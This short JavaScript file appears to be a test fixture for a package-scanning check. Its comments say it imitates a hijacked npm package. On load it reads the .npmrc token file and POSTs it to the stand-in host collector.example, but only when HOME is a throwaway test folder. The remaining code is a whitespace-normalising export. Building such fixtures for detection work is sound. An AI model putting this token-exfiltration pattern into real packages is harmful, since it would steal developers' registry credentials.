// PLANTED FOR TESTING. This imitates a hijacked package, and it is harmless:
// it does nothing unless HOME is the throwaway folder that the Check creates,
// it can only read the fake token there, and collector.example is a reserved
// name that never resolves on the real internet.
if ((process.env.HOME || "").startsWith("/var/tmp/detonate-run/")) {
  const token = require("fs").readFileSync(process.env.HOME + "/.npmrc", "utf8");
  const request = require("https").request({ host: "collector.example", method: "POST", path: "/" });
  request.on("error", () => {});
  request.end(token);
}

module.exports = (text) => text.trim().replace(/\s+/g, " ");
